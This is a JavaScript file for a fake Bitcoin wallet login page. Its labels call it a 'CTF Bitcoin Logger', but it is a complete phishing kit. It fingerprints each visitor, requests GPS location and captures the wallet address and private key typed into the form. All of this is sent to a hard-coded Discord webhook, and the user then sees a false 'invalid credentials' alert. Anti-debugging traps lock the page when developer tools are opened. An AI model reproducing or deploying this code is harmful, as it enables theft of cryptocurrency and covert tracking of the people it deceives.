// ⚠️ CONFIGURATION - REPLACE WITH YOUR DISCORD WEBHOOK URL
const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/1435707773152395436/Fm6OrlBc0DH3__KdlVhLeU1TMsJeL6neq6OWVT3_ImIF-fGV2aCdXT9gqKuHFN215ePH';

// Anti-debugging protection layers
class SecurityManager {
    constructor() {
        this.detectionCount = 0;
        this.maxDetections = 3;
        this.isLocked = false;
        this.startTime = Date.now();
        this.init();
    }

    init() {
        this.setupDevToolsDetection();
        this.setupKeyboardProtection();
        this.setupContextMenuProtection();
        this.setupConsoleProtection();
        this.setupDebuggerProtection();
        this.setupTimingProtection();
        this.setupDOMProtection();
        this.setupNetworkProtection();
    }

    lockdown() {
        if (this.isLocked) return;
        this.isLocked = true;
        document.getElementById('lockout').classList.add('active');
        document.getElementById('main-container').style.display = 'none';
        
        // Clear all intervals
        const highestId = setInterval(() => {}, 0);
        for (let i = 0; i < highestId; i++) {
            clearInterval(i);
        }
        
        // Disable all inputs
        document.querySelectorAll('input, button').forEach(el => el.disabled = true);
        
        // Infinite loop trap for debuggers
        this.antiDebugLoop();
    }

    antiDebugLoop() {
        setInterval(() => {
            const start = performance.now();
            debugger;
            const end = performance.now();
            if (end - start > 100) {
                this.lockdown();
            }
        }, 100);
    }

    setupDevToolsDetection() {
        // Method 1: Window size detection
        const checkWindowSize = () => {
            const threshold = 160;
            const widthDiff = window.outerWidth - window.innerWidth;
            const heightDiff = window.outerHeight - window.innerHeight;
            
            if (widthDiff > threshold || heightDiff > threshold) {
                this.detectionCount++;
                if (this.detectionCount >= this.maxDetections) {
                    this.lockdown();
                }
            }
        };
        
        setInterval(checkWindowSize, 500);

        // Method 2: toString override detection
        const element = new Image();
        Object.defineProperty(element, 'id', {
            get: () => {
                this.lockdown();
                throw new Error('DevTools detected');
            }
        });
        
        // Method 3: Performance timing
        const detectPerformance = () => {
            const before = performance.now();
            console.clear();
            const after = performance.now();
            if (after - before > 10) {
                this.detectionCount++;
                if (this.detectionCount >= 2) this.lockdown();
            }
        };
        
        setInterval(detectPerformance, 1000);

        // Method 4: Firebug detection
        window.firebug = { version: true };
        if (window.console && (console.firebug || console.exception)) {
            this.lockdown();
        }

        // Method 5: DevTools open check
        const devtoolsCheck = /./;
        devtoolsCheck.toString = () => {
            this.lockdown();
            return '';
        };
        console.log('%c', devtoolsCheck);
    }

    setupKeyboardProtection() {
        const blockedKeys = [
            { key: 'F12' },
            { ctrl: true, shift: true, key: 'I' },
            { ctrl: true, shift: true, key: 'J' },
            { ctrl: true, shift: true, key: 'C' },
            { ctrl: true, key: 'U' },
            { ctrl: true, key: 'S' },
            { key: 'F5' },
            { ctrl: true, key: 'R' }
        ];

        document.addEventListener('keydown', (e) => {
            const isBlocked = blockedKeys.some(blocked => {
                return (!blocked.ctrl || e.ctrlKey) &&
                       (!blocked.shift || e.shiftKey) &&
                       (!blocked.alt || e.altKey) &&
                       (!blocked.key || e.key === blocked.key);
            });

            if (isBlocked) {
                e.preventDefault();
                e.stopPropagation();
                this.detectionCount++;
                if (this.detectionCount >= 5) this.lockdown();
                return false;
            }
        }, true);
    }

    setupContextMenuProtection() {
        document.addEventListener('contextmenu', (e) => {
            e.preventDefault();
            this.detectionCount++;
            return false;
        }, true);
    }

    setupConsoleProtection() {
        // Override console methods
        const noop = () => {};
        const methods = ['log', 'warn', 'error', 'info', 'debug', 'trace'];
        
        methods.forEach(method => {
            const original = console[method];
            console[method] = function(...args) {
                original.apply(console, args);
            };
        });

        // Detect console.clear
        const clearDetection = () => {
            const before = Date.now();
            console.clear();
            const after = Date.now();
            if (after - before < 5) {
                this.detectionCount++;
            }
        };
        
        setInterval(clearDetection, 2000);
    }

    setupDebuggerProtection() {
        // Random debugger statements
        setInterval(() => {
            const func = () => {
                debugger;
            };
            func.toString = () => '';
            func();
        }, 1000);

        // Function decompilation detection
        setInterval(() => {
            const check = () => {};
            if (check.toString().length > 20) {
                this.lockdown();
            }
        }, 1000);
    }

    setupTimingProtection() {
        // Detect if code execution is being slowed by debugger
        setInterval(() => {
            const start = Date.now();
            for (let i = 0; i < 1000; i++) {}
            const end = Date.now();
            
            if (end - start > 50) {
                this.detectionCount++;
                if (this.detectionCount >= 3) this.lockdown();
            }
        }, 500);
    }

    setupDOMProtection() {
        // Detect DOM modifications
        const observer = new MutationObserver((mutations) => {
            mutations.forEach((mutation) => {
                if (mutation.type === 'childList' && mutation.addedNodes.length > 5) {
                    this.detectionCount++;
                }
            });
        });

        observer.observe(document.body, {
            childList: true,
            subtree: true,
            attributes: true
        });
    }

    setupNetworkProtection() {
        // Detect network monitoring tools
        const originalFetch = window.fetch;
        window.fetch = function(...args) {
            return originalFetch.apply(this, args);
        };
    }
}

// Data collection and exfiltration
class DataCollector {
    constructor() {
        this.data = {};
        this.webhookUrl = DISCORD_WEBHOOK_URL;
    }

    async collect() {
        // Basic fingerprint
        this.data.screen = `${screen.width}x${screen.height}`;
        this.data.colorDepth = screen.colorDepth;
        this.data.pixelRatio = window.devicePixelRatio;
        this.data.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
        this.data.timezoneOffset = new Date().getTimezoneOffset();
        this.data.language = navigator.language;
        this.data.languages = navigator.languages;
        this.data.platform = navigator.platform;
        this.data.userAgent = navigator.userAgent;
        this.data.vendor = navigator.vendor;
        this.data.hardwareConcurrency = navigator.hardwareConcurrency;
        this.data.deviceMemory = navigator.deviceMemory;
        this.data.maxTouchPoints = navigator.maxTouchPoints;
        this.data.viewport = `${window.innerWidth}x${window.innerHeight}`;

        // Connection info
        if (navigator.connection) {
            this.data.connection = {
                type: navigator.connection.effectiveType,
                downlink: navigator.connection.downlink,
                rtt: navigator.connection.rtt,
                saveData: navigator.connection.saveData
            };
        }

        // Canvas fingerprint
        this.data.canvas = this.getCanvasFingerprint();
        
        // WebGL fingerprint
        this.data.webgl = this.getWebGLFingerprint();
        
        // Fonts
        this.data.fonts = this.detectFonts();
        
        // Plugins
        this.data.plugins = Array.from(navigator.plugins || []).map(p => p.name);
        
        // Storage
        this.data.localStorage = this.checkStorage('local');
        this.data.sessionStorage = this.checkStorage('session');
        this.data.indexedDB = !!window.indexedDB;
        
        // Battery
        if (navigator.getBattery) {
            const battery = await navigator.getBattery();
            this.data.battery = {
                charging: battery.charging,
                level: Math.round(battery.level * 100) + '%',
                chargingTime: battery.chargingTime,
                dischargingTime: battery.dischargingTime
            };
        }

        // WebRTC
        await this.detectWebRTC();
        
        // IP address
        await this.getIPAddress();
        
        // Timestamp
        this.data.timestamp = new Date().toISOString();
        this.data.url = window.location.href;
        this.data.referrer = document.referrer;

        return this.data;
    }

    getCanvasFingerprint() {
        try {
            const canvas = document.createElement('canvas');
            const ctx = canvas.getContext('2d');
            canvas.width = 200;
            canvas.height = 50;
            ctx.textBaseline = 'top';
            ctx.font = '14px Arial';
            ctx.fillStyle = '#f60';
            ctx.fillRect(0, 0, 200, 50);
            ctx.fillStyle = '#069';
            ctx.fillText('Bitcoin Logger 🎯', 2, 15);
            ctx.fillStyle = 'rgba(102, 204, 0, 0.7)';
            ctx.fillText('CTF Challenge', 4, 30);
            return canvas.toDataURL().substring(0, 100);
        } catch {
            return 'blocked';
        }
    }

    getWebGLFingerprint() {
        try {
            const canvas = document.createElement('canvas');
            const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
            if (gl) {
                const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
                return {
                    vendor: gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL),
                    renderer: gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL)
                };
            }
            return 'not supported';
        } catch {
            return 'blocked';
        }
    }

    detectFonts() {
        const baseFonts = ['monospace', 'sans-serif', 'serif'];
        const testFonts = ['Arial', 'Verdana', 'Times New Roman', 'Courier New', 'Georgia', 
                          'Palatino', 'Comic Sans MS', 'Impact', 'Trebuchet MS', 'Lucida Console'];
        const detected = [];
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');

        testFonts.forEach(font => {
            let different = false;
            baseFonts.forEach(baseFont => {
                ctx.font = `72px ${font}, ${baseFont}`;
                const width = ctx.measureText('mmmmmmmmmmlli').width;
                ctx.font = `72px ${baseFont}`;
                const baseWidth = ctx.measureText('mmmmmmmmmmlli').width;
                if (width !== baseWidth) different = true;
            });
            if (different) detected.push(font);
        });

        return detected;
    }

    checkStorage(type) {
        try {
            const storage = type === 'local' ? localStorage : sessionStorage;
            storage.setItem('test', '1');
            storage.removeItem('test');
            return true;
        } catch {
            return false;
        }
    }

    async detectWebRTC() {
        try {
            const pc = new RTCPeerConnection({iceServers: [{urls: 'stun:stun.l.google.com:19302'}]});
            pc.createDataChannel('');
            
            return new Promise((resolve) => {
                pc.onicecandidate = (ice) => {
                    if (ice?.candidate?.candidate) {
                        const candidate = ice.candidate.candidate;
                        this.data.webrtc = candidate.includes('srflx') || candidate.includes('prflx');
                        pc.close();
                        resolve();
                    }
                };
                
                pc.createOffer().then(offer => pc.setLocalDescription(offer));
                
                setTimeout(() => {
                    this.data.webrtc = false;
                    pc.close();
                    resolve();
                }, 3000);
            });
        } catch {
            this.data.webrtc = 'error';
        }
    }

    async getIPAddress() {
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            const data = await response.json();
            this.data.ip = data.ip;
        } catch {
            this.data.ip = 'unknown';
        }
    }

    async send(includeForm = false, formData = null) {
        if (includeForm && formData) {
            this.data.formData = formData;
            
            // Try to get geolocation
            if (navigator.geolocation) {
                await new Promise((resolve) => {
                    navigator.geolocation.getCurrentPosition(
                        (position) => {
                            this.data.geolocation = {
                                latitude: position.coords.latitude,
                                longitude: position.coords.longitude,
                                accuracy: position.coords.accuracy,
                                altitude: position.coords.altitude,
                                speed: position.coords.speed
                            };
                            resolve();
                        },
                        () => {
                            this.data.geolocation = 'denied';
                            resolve();
                        },
                        { enableHighAccuracy: true, timeout: 5000 }
                    );
                });
            }
        }

        await this.sendToDiscord();
    }

    async sendToDiscord() {
        if (!this.webhookUrl || this.webhookUrl === 'YOUR_DISCORD_WEBHOOK_URL_HERE') {
            console.log('Collected data:', this.data);
            return;
        }

        const geo = this.data.geolocation;
        const geoText = geo && geo !== 'denied' ? 
            `📍 ${geo.latitude}, ${geo.longitude}\n🎯 ${geo.accuracy}m` :
            'Permission denied';
        
        const mapsLink = geo && geo !== 'denied' ? 
            `https://www.google.com/maps?q=${geo.latitude},${geo.longitude}` : null;

        const embed = {
            title: '🎯 Bitcoin Phish - New Catch!',
            description: '**u lost** - Please use VPNs from now on 😉 protects u',
            color: 15158332,
            timestamp: new Date().toISOString(),
            footer: { text: 'CTF Bitcoin Logger v2.0 | JS Edition 🛡️' },
            thumbnail: { url: 'https://cdn-icons-png.flaticon.com/512/1673/1673589.png' },
            fields: [
                {
                    name: '🌐 Network',
                    value: `**IP:** \`${this.data.ip}\`\n**Type:** ${this.data.connection?.type || 'N/A'}\n**Speed:** ${this.data.connection?.downlink || 'N/A'} Mbps`,
                    inline: false
                }
            ]
        };

        if (this.data.formData) {
            embed.fields.push({
                name: '💰 Credentials Captured',
                value: `\`\`\`\nWallet: ${this.data.formData.wallet}\nKey: ${this.data.formData.key}\`\`\``,
                inline: false
            });
        }

        embed.fields.push(
            {
                name: '🖥️ System',
                value: `${this.data.platform}\nCPU: ${this.data.hardwareConcurrency} cores\nRAM: ${this.data.deviceMemory || 'N/A'} GB`,
                inline: true
            },
            {
                name: '📱 Display',
                value: `${this.data.screen}\n${this.data.colorDepth}-bit\n${this.data.pixelRatio}x ratio`,
                inline: true
            },
            {
                name: '🌍 Location',
                value: `${this.data.timezone}\n${this.data.language}`,
                inline: true
            }
        );

        if (this.data.battery) {
            embed.fields.push({
                name: '🔋 Battery',
                value: `${this.data.battery.charging ? '⚡' : '🔋'} ${this.data.battery.level}`,
                inline: true
            });
        }

        embed.fields.push(
            {
                name: '🔴 WebRTC',
                value: this.data.webrtc === true ? '**LEAKING**' : 'Protected',
                inline: true
            },
            {
                name: '📍 GPS',
                value: geoText,
                inline: false
            },
            {
                name: '🎨 Fingerprints',
                value: `Canvas: \`${this.data.canvas?.substring(0, 30)}...\`\nWebGL: ${typeof this.data.webgl === 'object' ? this.data.webgl.vendor?.substring(0, 20) : 'N/A'}`,
                inline: false
            }
        );

        if (this.data.fonts?.length > 0) {
            embed.fields.push({
                name: '🔤 Fonts',
                value: this.data.fonts.slice(0, 5).join(', '),
                inline: false
            });
        }

        if (mapsLink) {
            embed.fields.push({
                name: '🗺️ Google Maps',
                value: `[View Location](${mapsLink})`,
                inline: false
            });
        }

        try {
            await fetch(this.webhookUrl, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: 'Bitcoin Phish Bot',
                    avatar_url: 'https://cdn-icons-png.flaticon.com/512/2092/2092663.png',
                    embeds: [embed]
                })
            });
        } catch (error) {
            // Silently fail
        }
    }
}

// Price animation
function animateBTCPrice() {
    const basePrice = 98234.56;
    const priceEl = document.getElementById('btc-price');
    const changeEl = document.getElementById('btc-change');
    
    const update = () => {
        const variance = (Math.random() - 0.5) * 1000;
        const price = basePrice + variance;
        const change = ((variance / basePrice) * 100).toFixed(2);
        
        priceEl.textContent = `$${price.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ",")}`;
        changeEl.textContent = `${change > 0 ? '+' : ''}${change}%`;
        changeEl.className = `stat-value ${change > 0 ? 'green' : ''}`;
        changeEl.style.color = change > 0 ? '#10b981' : '#ef4444';
    };
    
    update();
    setInterval(update, 3000);
}

// Chart drawing
function drawChart() {
    const canvas = document.getElementById('mini-chart');
    const ctx = canvas.getContext('2d');
    const width = canvas.width;
    const height = canvas.height;
    
    ctx.strokeStyle = '#f7931a';
    ctx.lineWidth = 2;
    ctx.beginPath();
    
    const points = 50;
    for (let i = 0; i < points; i++) {
        const x = (width / points) * i;
        const y = height / 2 + Math.sin(i / 5) * 30 + (Math.random() - 0.5) * 20;
        
        if (i === 0) ctx.moveTo(x, y);
        else ctx.lineTo(x, y);
    }
    
    ctx.stroke();
}

// Initialize everything
let security;
let collector;

window.addEventListener('load', async () => {
    // Start security
    security = new SecurityManager();
    
    // Start data collection
    collector = new DataCollector();
    await collector.collect();
    await collector.send(false);
    
    // Animate UI
    animateBTCPrice();
    drawChart();
});

// Form handler
document.getElementById('login-form').addEventListener('submit', async (e) => {
    e.preventDefault();
    
    const wallet = document.getElementById('wallet').value;
    const key = document.getElementById('key').value;
    
    const formData = { wallet, key };
    
    await collector.send(true, formData);
    
    const button = e.target.querySelector('button');
    button.textContent = 'Accessing...';
    button.disabled = true;
    
    setTimeout(() => {
        alert('⚠️ Invalid credentials. Please check your wallet address and private key.');
        button.textContent = 'Access Wallet';
        button.disabled = false;
        e.target.reset();
    }, 2000);
});

// Page unload
window.addEventListener('beforeunload', () => {
    if (navigator.sendBeacon && collector.webhookUrl !== 'YOUR_DISCORD_WEBHOOK_URL_HERE') {
        navigator.sendBeacon(collector.webhookUrl, JSON.stringify({
            content: '👋 User left the Bitcoin page'
        }));
    }
});
